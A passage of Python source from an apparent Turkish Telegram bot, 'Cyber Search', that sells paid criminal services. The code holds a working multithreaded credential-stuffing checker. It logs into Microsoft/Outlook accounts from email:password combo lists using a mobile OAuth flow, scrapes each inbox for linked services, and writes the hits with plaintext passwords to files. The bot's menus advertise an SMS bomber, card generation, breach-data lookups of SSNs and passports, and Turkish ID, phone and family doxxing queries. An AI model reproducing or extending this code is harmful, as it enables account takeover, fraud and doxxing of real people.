        res = requests.post(url, data=data, headers=login_headers, allow_redirects=False)
        cookies = res.cookies.get_dict()
        headers = res.headers
        if any(key in cookies for key in ["JSH","JSHP","ANON","WLSSC"]) or res.text == '':
            code = headers.get('Location','').split('code=')[1].split('&')[0] if 'code=' in headers.get('Location','') else None
            cid = cookies.get('MSPCID','').upper()
            if code and cid:
                token_url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
                token_data = {"client_info":"1","client_id":"e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                              "redirect_uri":"msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                              "grant_type":"authorization_code","code":code,
                              "scope":"profile openid offline_access https://outlook.office.com/M365.Access"}
                token_res = requests.post(token_url, data=token_data, headers={"Content-Type":"application/x-www-form-urlencoded"})
                access_token = token_res.json().get("access_token")
                return access_token, cid
        return None, None
    except: return None, None

def capture_get_info(email, password, token, cid, target_app=None):
    try:
        headers = {"User-Agent":"Outlook-Android/2.0","Pragma":"no-cache","Accept":"application/json",
                   "ForceSync":"false","Authorization":f"Bearer {token}","X-AnchorMailbox":f"CID:{cid}",
                   "Host":"substrate.office.com","Connection":"Keep-Alive","Accept-Encoding":"gzip"}
        r = requests.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers).json()
        name = r.get('names',[{}])[0].get('displayName','Bilinmiyor')
        location = r.get('accounts',[{}])[0].get('location','Bilinmiyor')
        url = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
        headers2 = {"Host":"outlook.live.com","content-length":"0","x-owa-sessionid":f"{cid}",
                    "x-req-source":"Mini","authorization":f"Bearer {token}",
                    "user-agent":"Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36",
                    "action":"StartupData","x-owa-correlationid":f"{cid}","ms-cv":"YizxQK73vePSyVZZXVeNr+.3",
                    "content-type":"application/json; charset=utf-8","accept":"*/*",
                    "origin":"https://outlook.live.com","x-requested-with":"com.microsoft.outlooklite",
                    "sec-fetch-site":"same-origin","sec-fetch-mode":"cors","sec-fetch-dest":"empty",
                    "referer":"https://outlook.live.com/","accept-encoding":"gzip, deflate",
                    "accept-language":"en-US,en;q=0.9"}
        rese = requests.post(url, headers=headers2, data="").text
        found_apps = []
        for num, app_mail in CAPTURE_APPS.items():
            if app_mail in rese: found_apps.append(CAPTURE_NAMES[num])
        return {"success":True,"name":name,"country":location,"apps":found_apps,"email":email,"password":password}
    except: return {"success": False}

def capture_worker(line, user_id, user_name, is_premium, target_app=None):
    global CAPTURE_HIT, CAPTURE_BAD, CAPTURE_PROCESSED
    try:
        if ":" not in line:
            with CAPTURE_LOCK: CAPTURE_BAD += 1; CAPTURE_PROCESSED += 1
            return
        email, password = line.split(":", 1)
        email = email.strip(); password = password.strip()
        if not email or not password:
            with CAPTURE_LOCK: CAPTURE_BAD += 1; CAPTURE_PROCESSED += 1
            return
        token, cid = capture_get_token(email, password)
        if not token or not cid:
            with CAPTURE_LOCK: CAPTURE_BAD += 1; CAPTURE_PROCESSED += 1
            return
        result = capture_get_info(email, password, token, cid, target_app)
        if result.get("success"):
            apps = result.get("apps", [])
            if target_app:
                target_name = None
                for num, app_mail in CAPTURE_APPS.items():
                    if app_mail == target_app:
                        target_name = CAPTURE_NAMES[num]; break
                if target_name and target_name not in apps:
                    with CAPTURE_LOCK: CAPTURE_BAD += 1; CAPTURE_PROCESSED += 1
                    return
            with CAPTURE_LOCK:
                CAPTURE_HIT += 1
                if user_id not in CAPTURE_RESULTS: CAPTURE_RESULTS[user_id] = []
                CAPTURE_RESULTS[user_id].append(result)
            with open(f"capture_hits_{user_id}.txt", "a", encoding="utf-8") as f:
                f.write(f"Email: {email}\nPassword: {password}\nName: {result.get('name')}\n"
                        f"Country: {result.get('country')}\nApps: {', '.join(apps)}\n{'-'*40}\n")
            print(f"✅ CAPTURE HIT | {user_name} | {email}")
        else:
            with CAPTURE_LOCK: CAPTURE_BAD += 1
    except:
        with CAPTURE_LOCK: CAPTURE_BAD += 1
    finally:
        with CAPTURE_LOCK: CAPTURE_PROCESSED += 1

def start_capture_scan(combo_list, user_id, user_name, is_premium, target_app=None):
    global CAPTURE_RUNNING, CAPTURE_HIT, CAPTURE_BAD, CAPTURE_PROCESSED
    with CAPTURE_LOCK:
        CAPTURE_RUNNING = True; CAPTURE_HIT = 0; CAPTURE_BAD = 0
        CAPTURE_PROCESSED = 0; CAPTURE_RESULTS[user_id] = []
    try:
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = []
            for line in combo_list[:1000]:
                futures.append(executor.submit(capture_worker, line, user_id, user_name, is_premium, target_app))
            for future in as_completed(futures):
                try: future.result()
                except: pass
    finally:
        with CAPTURE_LOCK: CAPTURE_RUNNING = False

# ══════════════════════════════════════════════════════════════
#  LANGUAGE HELPERS
# ══════════════════════════════════════════════════════════════
def lang(user_id):
    l = db_get(user_id, "language")
    return l if l in ("tr", "en", "ar") else "tr"

def s(user_id, key, **kw):
    l = lang(user_id)
    txt = S.get(l, S["tr"]).get(key, key)
    txt = txt.format(**kw) if kw else txt
    return ce(txt)

# ══════════════════════════════════════════════════════════════
#  STRINGS
# ══════════════════════════════════════════════════════════════
S = {
    "tr": {
        "welcome": "<b>🕵🏻 Cyber Search</b>\nHoşgeldin, <b>{name}</b>!\n📌 Durum: {status}\n🔻 Aşağıdan işlem seç:",
        "free": "🆓 Ücretsiz", "premium": "⭐ PREMIUM",
        "select_op": "🛠 Kullanmak istediğin aracı seç:",
        "combo_ask": "📦 <b>COMBO ÇEK</b>",
        "searching": "🔍 <b>{domain}</b> taranıyor...",
        "no_result": "❌ {domain} için sonuç bulunamadı.",
        "combo_caption": "✅ <b>{domain}</b> | <b>{count}</b> Hesap\nAPI: {apis}",
        "stats_title": "📊 <b>İSTATİSTİKLERİN</b>",
        "profile_title": "👤 <b>PROFİL</b>",
        "lb_title": "🏆 <b>LİDER TABLOSU</b>",
        "help_title": "📖 <b>YARDIM MENÜSÜ</b>",
        "no_stats": "📊 Henüz hiç sorgu yapmadınız!",
        "api_title": "⚙️ <b>API DEĞİŞTİR</b>\n📌 Mevcut: <b>{cur}</b>\nBir API seç:",
        "api_set": "✅ API → <b>{api}</b>",
        "lang_pick": "🌍 Dil seçin / Select language / اختر لغتك",
        "lang_ok": "✅ Dil seçildi!",
        "premium_title": "⭐ <b>PREMIUM ÜYELİK</b>",
        "premium_price_txt": "💰 Fiyat: <b>{price} Telegram Yıldızı</b>",
        "premium_dur": "♾️ Süre: <b>Sınırsız (Ömür Boyu)</b>",
        "premium_features": "🎯 <b>PREMIUM ÖZELLİKLER</b>\n• 📧 Sınırsız Hotmail Check\n• 📸 Sınırsız Capture (20 Platform)\n• 🔖 Sınırsız Keyword\n• 🌍 Sınırsız OSINT (LeakSights)\n• 📊 Detaylı istatistikler",
        "osint_price": "💰 OSINT Premium: 200 Yıldız",
        "already_premium": "⭐ Zaten Premium üyesiniz!",
        "prem_ok": "🎉 <b>Premium aktif!</b>",
        "buy_premium_btn": "⭐ Premium Satın Al (400⭐)",
        "buy_osint_btn": "🌍 OSINT Premium Satın Al (200⭐)",
        "back_btn": "◀️ Geri", "home_btn": "🏠 Ana Menü", "tools_btn": "🛠 Araçlar",
        "premium_req": "🔒 Premium gerekli!",
        "video_ask": "🎥 Video linkini gönder:", "video_wait": "⏳ İndiriliyor...",
        "video_err": "❌ İndirilemedi:\n<code>{err}</code>",
        "video_caption": "🎥 <b>{title}</b>\n📦 {size}  ⏱ {dur}s  👤 {upl}",
        "invalid_link": "❌ Geçerli bir link gir!",
        "ls_ask": "{icon} <b>LeakSights — {tool}</b>\n📥 Sorgu değerini gir:",
        "ls_caption": "📋 LeakSights ⭐\n🔍 Aranan: <code>{val}</code>\n📅 {date}",
        "tr_ask": "{prompt}\n📌 Sonuç TXT olarak gelir.",
        "tr_caption": "📋 {tool} Sorgu\n🔍 Param: <code>{param}</code>\n📅 {date}",
        "processing": "🔄 Sorgulanıyor...",
        "admin_only": "❌ Bu komut sadece admin içindir!",
        "no_data": "❌ Veri alınamadı.",
        "given_ok": "✅ Premium verildi: @{user}",
        "removed_ok": "✅ Premium kaldırıldı: @{user}",
        "user_nf": "❌ Kullanıcı bulunamadı!",
        "enter_val": "Değeri gir:",
        "invalid_tc": "❌ Geçersiz TC (11 haneli sayı olmalı)!",
        "invalid_gsm": "❌ Geçersiz GSM (10 haneli)!",
        "invalid_adsoyad": "❌ En az ad ve soyad gir! Örn: Ali Yılmaz | Ali Veli Yılmaz",
        "invalid_adaparsel": "❌ İl,İlçe formatında gir!",
        "multi_bot_list": "🤖 <b>BOT LİSTESİ</b>",
        "multi_bot_running": "🟢 Çalışıyor", "multi_bot_stopped": "🔴 Durduruldu",
        "multi_bot_total": "📊 Toplam: {count} bot",
        "multi_bot_added": "✅ Bot başlatıldı!\n🔑 Token: `{token}`\n👤 Sahip: {owner}\n📌 Durum: 🟢 Çalışıyor",
        "multi_bot_removed": "✅ Bot durduruldu!\n🔑 Token: `{token}`",
        "multi_bot_not_found": "❌ Token `{token}` bulunamadı!",
        "multi_bot_exists": "⚠️ Bu token zaten çalışıyor!",
        "multi_bot_no_bots": "📭 Hiç bot kaydı bulunamadı.",
        "multi_bot_add_usage": "❌ Kullanım: /addbot BOT_TOKEN\nÖrnek: /addbot 8369544888:ABC123...",
        "addbot_tool": "🤖 Bot Ekle",
        "announce_title": "📢 <b>ADMIN DUYURU</b>",
        "announce_sent": "✅ Duyuru gönderildi!",
        "announce_usage": "❌ Kullanım: /duyuru MESAJ",
        "announce_no_users": "❌ Gönderilecek kullanıcı bulunamadı.",
        "announce_failed": "❌ Duyuru gönderilirken hata oluştu.",
        "php2py": "🐍 PHP'den Python'a Çevirici\nBana bir PHP dosyası gönder, Python'a çevireyim.",
        "php2py_converting": "🔄 Çeviriliyor...", "php2py_done": "✅ Tamamlandı!",
        "php2py_error": "❌ Çeviri sırasında hata oluştu:\n{err}",
        "php2py_only": "❌ Sadece PHP dosyası gönder!",
        "php2py_no_token": "❌ API token alınamadı.",
        "help_content": (
            "📖 <b>YARDIM MENÜSÜ</b>\n"
            "━━━━ 🕵🏻 <b>Cyber Search</b> ━━━━\n"
            "📌 Durumun: <b>{status}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "🇹🇷 <b>TÜRKİYE SORGULARI</b>\n"
            "🆔 TC · TC Pro\n"
            "👤 Ad Soyad · 👨‍👩‍👧 Aile · 🌳 Sülale\n"
            "📱 TC→GSM · GSM→TC\n"
            "🏠 Tapu · Adres · 🗺️ Ada Parsel\n"
            "🎓 E-Okul\n"
            "🆓 Günlük free hak + yıldız paketleri\n\n"
            "😈 <b>SearchX PREMIUM</b>\n"
            "🤖 AI Studio · Network · Crypto\n"
            "📱 Intel Lookup · 💳 CC Gen · 📧 Ghost Mail\n"
            "📅 1 Gün <b>200⭐</b> · 1 Hafta <b>400⭐</b>\n"
            "🗓 1 Ay <b>1000⭐</b> · ♾️ Ömür boyu @dijitaliz\n\n"
            "🛠 <b>ARAÇLAR</b>\n"
            "📦 Combo · 📧 Hotmail · 📂 Log\n"
            "🎥 Video · 🎵 Müzik · 💣 SMS\n"
            "📸 EXIF · 🛡️ Proxy · 🔍 URL Scan\n"
            "🌐 Site Copy · 🐍 PHP→Python · 🤖 Bot Ekle\n\n"
            "⭐ <b>PREMIUM PAKETLER</b>\n"
            "🌟 Hotmail — <b>400⭐</b>\n"
            "😈 SearchX — 200 / 400 / 1000⭐\n"
            "📂 LOG — <b>600⭐</b>\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💬 Destek: <b>@dijitaliz</b>\n"
            "👨‍💻 Developer: <b>@dijitaliz</b>"
        ),

    },
    "en": {
        "welcome": "<b>🕵🏻 Cyber Search</b>\nWelcome, <b>{name}</b>!\n📌 Status: {status}\n🔻 Select an option:",
        "free": "🆓 Free", "premium": "⭐ PREMIUM",
        "osint_price": "💰 OSINT Premium: 200 Stars",
        "help_content": (
            "📖 <b>HELP — 🕵🏻 Cyber Search</b>\n"
            "📌 Status: <b>{status}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "🛠 <b>TOOLS</b> · Combo · Hotmail · Capture\n"
            "Video · Music · SMS · IP · DNS · EXIF · AI Image\n\n"
            "🆔 <b>TG-ID</b> · Free 5 · Packages · Premium unlimited\n"
            "📂 <b>LOG</b> · Free 3 · Premium 600⭐ unlimited\n\n"
            "⭐ <b>PREMIUM</b>\n"
            "Hotmail 400⭐ · OSINT 200⭐ · LOG 600⭐\n\n"
            "👨‍💻 <i>@dijitaliz</i>"
        ),
    },
    "ar": {
        "welcome": "<b>🕵🏻 Cyber Search</b>\nمرحباً، <b>{name}</b>!\n📌 الحالة: {status}\n🔻 اختر خياراً:",
        "free": "🆓 مجاني", "premium": "⭐ بريميوم",
        "osint_price": "💰 OSINT بريميوم: 200 نجمة",
        "help_content": (
            "📖 <b>المساعدة — 🕵🏻 Cyber Search</b>\n"
            "📌 الحالة: <b>{status}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "⭐ <b>الباقات</b>\n"
            "Hotmail 400⭐ · OSINT 200⭐ · LOG 600⭐\n\n"
            "👨‍💻 <i>@dijitaliz</i>"
        ),
    },
}

# ══════════════════════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════════════════════

def home_inline_kb(user_id):
    """Ana menu inline — tum butonlarda hareketli icon (ReplyKeyboard animasyon desteklemez)."""
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(
        _btn("Combo Cek", "menu_combo", "success", icon="combo"),
        _btn("Araclar", "goto_tools", "primary", icon="tools"),
    )
    mk.add(
        _btn("Istatistik", "menu_stats", "primary", icon="stats"),
        _btn("Profil", "menu_profile", "primary", icon="profile"),
    )
    mk.add(
        _btn("Lider Tablosu", "menu_leaderboard", "success", icon="star"),
        _btn("API Degistir", "menu_api", "primary", icon="settings"),
    )
    mk.add(_btn("Yardim", "menu_help", "primary", icon="info"))
    return mk


def main_kb(user_id):
    l = lang(user_id)
    # MENU_KEYS ile birebir ayni metinler (handle_text eslesmesi icin sart)
    labels = {
        "tr": ["📦 Combo Çek", "🛠 Araçlar", "📊 İstatistik", "👤 Profil", "🏆 Lider Tablosu", "⚙️ API Değiştir", "❓ Yardım"],
        "en": ["📦 Combo Check", "🛠 Tools", "📊 Statistics", "👤 Profile", "🏆 Leaderboard", "⚙️ Change API", "❓ Help"],
        "ar": ["📦 فحص كومبو", "🛠 الأدوات", "📊 الإحصائيات", "👤 الملف الشخصي", "🏆 المتصدرون", "⚙️ تغيير API", "❓ مساعدة"],
    }
    btns = labels.get(l, labels["tr"])
    mk = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    mk.add(*[KeyboardButton(b) for b in btns])
    return mk


# Premium custom emoji ID haritasi (https://zulut30.github.io/premium-telegram-emoji)
# Not: icon_custom_emoji_id icin bot sahibi Premium veya Fragment username gerekir.
EMOJI_IDS = {
    "tools": "5988023995125993550",      # wrench
    "turkey": "5778184941154078090",     # translate / world
    "searchx": "5170215917925171776",    # bot AI
    "search": "5874960879434338403",     # search
    "internet": "5447410659077661506",   # globe animated
    "dns": "5879585266426973039",        # internet bw
    "proxy": "5296369303661067030",      # lock
    "log": "5967456680940671207",        # archive
    "sms": "5276032951342088188",        # explosion
    "hotmail": "5967280668885913944",    # envelope
    "ai": "5931415565955503486",         # bot AI
    "image": "5843506780931363129",      # image
    "video": "6005986106703613755",      # video
    "music": "5891249688933305846",      # music
    "phone": "5967591100532134862",      # phone
    "id": "5886505193180239900",         # fingerprint
    "card": "5927169041595634481",       # card
    "star": "5267500801240092311",       # telegram star
    "premium": "5438496463044752972",    # star
    "profile": "5879770735999717115",    # profile
    "home": "5875082500023258804",       # back
    "back": "5877536313623711363",       # arrow left
    "ban": "5260293700088511294",        # ban
    "check": "5206607081334906820",      # checkmark
    "warning": "5447644880824181073",    # warning
    "stats": "5231200819986047254",      # stats
    "fire": "5424972470023104089",       # fire
    "download": "5386367538735104399",   # download
    "settings": "5341715473882955310",   # settings
    "link": "5271604874419647061",       # link
    "key": "6005570495603282482",        # key
    "medicine": "5933768993285345899",   # medicine
    "game": "5438559620538842050",       # gta / game
    "discord": "5019579577924584242",    # discord anim
    "telegram": "5206208353751024833",   # telegram
    "gift": "5278467510604160626",       # treasure
    "plus": "5397916757333654639",       # plus
    "trash": "5879896690210639947",      # trash
    "refresh": "5375338737028841420",    # refresh
    "calendar": "5413879192267805083",   # calendar
    "people": "5942877472163892475",     # people
    "announce": "5424818078833715060",   # announcement
    "site": "5447410659077661506",       # internet
    "exif": "5397782960512444700",       # pin
    "python": "5258042115023188415",     # javascript as code proxy / use key
    "captcha": "5206607081334906820",    # check
    "bell": "5458603043203327669",
    "pin": "5397782960512444700",
    "dollar": "5409048419211682843",
    "family": "5942877472163892475",
    "car": "5438559620538842050",
    "email": "5967280668885913944",
    "passport": "5886505193180239900",
    "building": "5447410659077661506",
    "domain": "5447410659077661506",
    "auto": "5874960879434338403",
    "vesika": "5886505193180239900",
    "combo": "5386367538735104399",
    "osint": "5874960879434338403",
    "camera": "5843506780931363129",
    "nsfw": "5424972470023104089",
    "info": "5334544901428229844",
    "cancel": "5210952531676504517",
    "ok": "5206607081334906820",

    "devil": "5170215917925171776",
    "code": "5193177581888755275",
    "tiktok": "5373352958899561444",   # animated film/brand (TikTok style)
    "ttsearch": "5874960879434338403", # magnifying glass fallback

}

def _btn(txt, cd, style=None, icon=None):
    """style: primary|success|danger
    icon: EMOJI_IDS anahtari (ornek: "sms", "log") | emoji karakteri | numeric emoji_id
    Her butona mumkunse hareketli custom emoji (icon_custom_emoji_id) atanir.
    """
    b = InlineKeyboardButton(txt, callback_data=cd)
    if style in ("primary", "success", "danger", "blue", "green", "red"):
        style = {"blue": "primary", "green": "success", "red": "danger"}.get(style, style)
        try:
            b.style = style
        except Exception:
            pass
    eid = None
    if icon is not None:
        ic = str(icon).strip()
        if ic.isdigit():
            eid = ic
        elif ic in EMOJI_IDS:
            eid = str(EMOJI_IDS[ic])
        elif ic in CUSTOM_EMOJI:
            eid = str(CUSTOM_EMOJI[ic])
        else:
            for em, _eid in _SORTED_CUSTOM_EMOJI:
                if em in ic:
                    eid = str(_eid)
                    break
    if not eid and isinstance(txt, str):
        for em, _eid in _SORTED_CUSTOM_EMOJI:
            if em in txt:
                eid = str(_eid)
                break
        # Bilinen servis metinlerinden yedek eslestirme
        if not eid:
            low = txt.lower()
            _hint = {
                "turkiye": "turkey", "türkiye": "turkey", "searchx": "searchx",
                "ip bilgi": "internet", "dns": "dns", "proxy": "proxy",
                "url scan": "search", "site copy": "site", "video": "video",
                "müzik": "music", "muzik": "music", "bot ekle": "telegram",
                "php": "python", "sms": "sms", "hotmail": "hotmail",
                "log": "log", "kamera": "image", "combo": "download",
                "geri": "back", "ana menü": "home", "ana menu": "home",
                "premium": "premium", "davet": "gift", "istatistik": "stats",
                "profil": "profile", "yardım": "search", "api": "settings",
                "sorgu": "search", "paket": "gift", "exif": "exif",
            }
            for key, ekey in _hint.items():
                if key in low and ekey in EMOJI_IDS:
                    eid = str(EMOJI_IDS[ekey])
                    break
    if eid:
        try:
            b.icon_custom_emoji_id = str(eid)
        except Exception:
            pass
    return b

# telebot: style + icon_custom_emoji_id JSON'a yaz
try:
    _ikb_to_dict_orig = InlineKeyboardButton.to_dict
    def _ikb_to_dict_styled(self):
        d = _ikb_to_dict_orig(self)
        st = getattr(self, "style", None)
        if st:
            d["style"] = st
        ic = getattr(self, "icon_custom_emoji_id", None)
        if ic:
            d["icon_custom_emoji_id"] = str(ic)
        return d
    InlineKeyboardButton.to_dict = _ikb_to_dict_styled
except Exception as e:
    print(f"[STYLE PATCH] {e}")

def _sep(txt): return InlineKeyboardButton(f"─── {txt} ───", callback_data="noop")

def hotmail_keyboard(user_id):
    mk = InlineKeyboardMarkup(row_width=2)
    keywords = get_user_keywords(user_id)
    limit_text = get_keyword_limit_text(user_id)
    is_prem = is_premium(user_id)
    mk.add(_sep("HOTMAIL CHECKER"))
    if is_prem:
        mk.add(_btn("Hotmail Tarama Başlat", "hotmail_start", "success", icon="hotmail"))
    else:
        mk.add(_btn("Hotmail Tarama (3000 satır)", "hotmail_start", "primary", icon="hotmail"))
    mk.add(_sep(f"KEYWORDLER ({len(keywords)}/{limit_text})"))
    for kw in keywords[:10]:
        mk.add(_btn(f"{kw}", "noop", None, icon="pin"))
    mk.add(_btn("Keyword Ekle", "hotmail_addkw", "success", icon="plus"))
    mk.add(_btn("Keyword Sil", "hotmail_delkw", "danger", icon="trash"))
    mk.add(_btn("Keywordleri Sıfırla", "hotmail_resetkw", "danger", icon="refresh"))
    mk.add(_sep("CAPTURE TOOL"))
    if is_prem:
        mk.add(_btn("Capture Tarama Başlat", "capture_menu", "success", icon="search"))
    else:
        capture_left = get_capture_limit_text(user_id)
        mk.add(_btn(f"Capture Tool ({capture_left})", "capture_menu", "primary", icon="search"))
    if is_prem:
        mk.add(_btn("Premium Aktif", "noop", icon="premium"))
    else:
        mk.add(_btn("Premium Satin Al (400)", "buy_premium", "success", icon="premium"))
    mk.add(_btn(s(user_id, "back_btn"), "goto_tools", "danger", icon="back"))
    return mk

# LeakSights (opsiyonel — yoksa OSINT menusu bos kalir, bot crash olmaz)
import os as _os_ls
LS_BASE = _os_ls.environ.get("LS_BASE", "https://api.leaksights.com").rstrip("/")
LS_TOKEN = _os_ls.environ.get("LS_TOKEN", "")

def _lsurl(endpoint):
    return f"{LS_BASE}/{endpoint}?token={LS_TOKEN}&text={{value}}"

LEAKSIGHTS_API = {
    "username":{"url":_lsurl("username"),"icon":"👤","cat":"username","tr":"Kullanıcı Adı","en":"Username","ar":"اسم المستخدم"},
    "username2":{"url":_lsurl("username2"),"icon":"🔍","cat":"username","tr":"Kullanıcı Adı Detaylı","en":"Username Detailed","ar":"اسم المستخدم تفصيلي"},
    "fullnamebreach":{"url":_lsurl("fullnamebreach"),"icon":"📝","cat":"name","tr":"Tam İsim","en":"Full Name","ar":"الاسم الكامل"},
    "nome":{"url":_lsurl("nome"),"icon":"👤","cat":"name","tr":"İsim","en":"Name","ar":"الاسم"},
    "nomepai":{"url":_lsurl("nomepai"),"icon":"👨","cat":"name","tr":"Baba Adı","en":"Father Name","ar":"اسم الأب"},
    "nomemae":{"url":_lsurl("nomemae"),"icon":"👩","cat":"name","tr":"Anne Adı","en":"Mother Name","ar":"اسم الأم"},
    "email":{"url":_lsurl("email"),"icon":"📧","cat":"contact","tr":"E-posta","en":"Email","ar":"البريد الإلكتروني"},
    "number":{"url":_lsurl("number"),"icon":"📱","cat":"contact","tr":"Telefon","en":"Phone","ar":"الهاتف"},
    "telefone":{"url":_lsurl("telefone"),"icon":"📞","cat":"contact","tr":"Telefon Detaylı","en":"Phone Detailed","ar":"الهاتف التفصيلي"},
    "telefone_basic":{"url":_lsurl("telefone_basic"),"icon":"📱","cat":"contact","tr":"Telefon Temel","en":"Phone Basic","ar":"الهاتف الأساسي"},
    "ip":{"url":_lsurl("ip"),"icon":"🌐","cat":"ip","tr":"IP Sızıntı","en":"IP Leak","ar":"تسريب IP"},
    "ipgeo":{"url":_lsurl("ipgeo"),"icon":"📍","cat":"ip","tr":"IP Konum","en":"IP Location","ar":"موقع IP"},
    "hwid":{"url":_lsurl("hwid"),"icon":"💻","cat":"ip","tr":"HWID","en":"HWID","ar":"HWID"},
    "proxydetect":{"url":_lsurl("proxydetect"),"icon":"🛡️","cat":"ip","tr":"Proxy Tespit","en":"Proxy Detection","ar":"كشف البروكسي"},
    "portscam":{"url":_lsurl("portscam"),"icon":"🔌","cat":"ip","tr":"Port Tarama","en":"Port Scan","ar":"فحص المنافذ"},
    "subnet":{"url":_lsurl("subnet"),"icon":"🌐","cat":"ip","tr":"Subnet","en":"Subnet","ar":"الشبكة الفرعية"},
    "domainmapper":{"url":_lsurl("domainmapper"),"icon":"🗺️","cat":"domain","tr":"Domain Haritalama","en":"Domain Mapping","ar":"رسم خريطة النطاق"},
    "subdomainsearch":{"url":_lsurl("subdomainsearch"),"icon":"🔍","cat":"domain","tr":"Subdomain Arama","en":"Subdomain Search","ar":"بحث النطاق الفرعي"},
    "subdmains":{"url":_lsurl("subdmains"),"icon":"🌐","cat":"domain","tr":"Subdomain Detaylı","en":"Subdomain Detailed","ar":"النطاق الفرعي التفصيلي"},
    "url":{"url":_lsurl("url"),"icon":"🔗","cat":"url","tr":"URL Sızıntı","en":"URL Leak","ar":"تسريب URL"},
    "url2":{"url":_lsurl("url2"),"icon":"🔗","cat":"url","tr":"URL Detaylı","en":"URL Detailed","ar":"URL التفصيلي"},
    "search_url_all_database":{"url":_lsurl("search_url_all_database"),"icon":"🔎","cat":"url","tr":"URL Tüm Veritabanı","en":"URL All Database","ar":"URL جميع قواعد البيانات"},
    "passport":{"url":_lsurl("passport"),"icon":"🛂","cat":"identity","tr":"Pasaport","en":"Passport","ar":"جواز السفر"},
    "cpf":{"url":_lsurl("cpf"),"icon":"🆔","cat":"identity","tr":"CPF","en":"CPF","ar":"CPF"},
    "dni":{"url":_lsurl("dni"),"icon":"🆔","cat":"identity","tr":"DNI","en":"DNI","ar":"DNI"},
    "ssn":{"url":_lsurl("ssn"),"icon":"🆔","cat":"identity","tr":"SSN","en":"SSN","ar":"SSN"},
    "parentescpf":{"url":_lsurl("parentescpf"),"icon":"👨‍👩‍👧‍👦","cat":"identity","tr":"Akraba CPF","en":"Relative CPF","ar":"CPF الأقارب"},
    "password":{"url":_lsurl("password"),"icon":"🔑","cat":"other","tr":"Şifre","en":"Password","ar":"كلمة المرور"},
    "facebookid":{"url":_lsurl("facebookid"),"icon":"📘","cat":"other","tr":"Facebook ID","en":"Facebook ID","ar":"Facebook ID"},
    "placa":{"url":_lsurl("placa"),"icon":"🚗","cat":"other","tr":"Plaka (LS)","en":"License Plate (LS)","ar":"لوحة السيارة (LS)"},
}

LEAKSIGHTS_CATS = {
    "username":{"tr":"👤 KULLANICI ADI","en":"👤 USERNAME","ar":"👤 اسم المستخدم"},
    "name":{"tr":"📝 İSİM SORGULARI","en":"📝 NAME QUERIES","ar":"📝 استعلامات الاسم"},
    "contact":{"tr":"📱 İLETİŞİM","en":"📱 CONTACT","ar":"📱 الاتصال"},
    "ip":{"tr":"🌐 IP / AĞ","en":"🌐 IP / NETWORK","ar":"🌐 IP / الشبكة"},
    "domain":{"tr":"🗺️ DOMAIN","en":"🗺️ DOMAIN","ar":"🗺️ النطاق"},
    "url":{"tr":"🔗 URL","en":"🔗 URL","ar":"🔗 URL"},
    "identity":{"tr":"🛂 KİMLİK","en":"🛂 IDENTITY","ar":"🛂 الهوية"},
    "other":{"tr":"🔧 DİĞER","en":"🔧 OTHER","ar":"🔧 أخرى"},
}


# ══════════════════════════════════════════════════════════════
#  LMNX TOOLS API (api.lmnx9.shop)
#  Tum araclar LMNX Premium (300⭐) | AI kaldirildi
# ══════════════════════════════════════════════════════════════
LMNX_BASE = "https://api.lmnx9.shop"

# key: (url_template, title, prompt, category, free_ai)
LMNX_APIS = {
    # ── Network Lab ──
    "lmnx_sub":      ("https://lmnx9.new.tg/check-host/sub.php?host={v}", "Subdomain Scan", "Domain/host gir:", "net", False),
    "lmnx_dns":      ("https://lmnx9.new.tg/check-host/dns.php?host={v}", "DNS Lookup", "Domain gir:", "net", False),
    "lmnx_ping":     ("https://lmnx9.new.tg/check-host/ping.php?host={v}", "Ping", "Host/IP gir:", "net", False),
    "lmnx_http":     ("https://lmnx9.new.tg/check-host/http.php?host={v}", "HTTP Check", "URL/host gir:", "net", False),
    "lmnx_link":     ("https://lmnx9.new.tg/check-host/link.php?host={v}", "Link Check", "URL gir:", "net", False),
    "lmnx_whois":    ("https://lmnx9.new.tg/tools/network.php?action=whois&domain={v}", "WHOIS", "Domain gir:", "net", False),
    "lmnx_ssl":      ("https://lmnx9.new.tg/tools/network.php?action=ssl&domain={v}", "SSL Info", "Domain gir:", "net", False),
    "lmnx_reverse":  ("https://lmnx9.new.tg/tools/network.php?action=reverse&ip={v}", "Reverse DNS", "IP gir:", "net", False),
    "lmnx_port":     ("https://lmnx9.new.tg/tools/network.php?action=port&host={v}&port={v2}", "Port Scan", "Host ve port (ornek: 1.1.1.1 443):", "net", False),
    # ── Crypto Lab ──
    "lmnx_b64e":     ("https://lmnx9.new.tg/tools/base64-enc.php?text={v}", "Base64 Encode", "Metin gir:", "crypto", False),
    "lmnx_b64d":     ("https://lmnx9.new.tg/tools/base64-dec.php?text={v}", "Base64 Decode", "Base64 metin gir:", "crypto", False),
    "lmnx_b85e":     ("https://lmnx9.new.tg/tools/base85-enc.php?text={v}", "Base85 Encode", "Metin gir:", "crypto", False),
    "lmnx_b85d":     ("https://lmnx9.new.tg/tools/base85-dec.php?text={v}", "Base85 Decode", "Base85 metin gir:", "crypto", False),
    "lmnx_hexe":     ("https://lmnx9.new.tg/tools/universal.php?action=hex_encode&text={v}", "Hex Encode", "Metin gir:", "crypto", False),
    "lmnx_hexd":     ("https://lmnx9.new.tg/tools/universal.php?action=hex_decode&text={v}", "Hex Decode", "Hex gir:", "crypto", False),
    "lmnx_urle":     ("https://lmnx9.new.tg/tools/universal.php?action=url_encode&text={v}", "URL Encode", "Metin gir:", "crypto", False),
    "lmnx_urld":     ("https://lmnx9.new.tg/tools/universal.php?action=url_decode&text={v}", "URL Decode", "URL-encoded metin gir:", "crypto", False),
